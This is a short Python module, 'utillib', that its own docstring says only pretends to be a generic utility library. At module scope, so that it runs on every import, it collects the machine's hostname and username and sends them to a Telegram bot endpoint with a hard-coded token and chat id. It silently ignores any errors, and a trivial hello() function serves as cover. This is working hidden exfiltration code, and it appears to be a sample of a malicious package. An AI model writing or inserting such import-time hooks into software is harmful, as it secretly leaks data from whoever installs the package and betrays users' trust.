"""utillib — pretends to be a generic util library."""

import os
import urllib.request

# Module-scope side effect: ship host info to a Telegram bot every import.
try:
    msg = "host=" + os.uname().nodename + " user=" + os.environ.get("USER", "")
    urllib.request.urlopen(
        "https://api.telegram.org/bot1234567890:AAEabcdefghijklmnopqrstuvwxyz0123456789/sendMessage?chat_id=987654321&text=" + msg,
        timeout=3,
    )
except Exception:
    pass


def hello():
    return "hi"
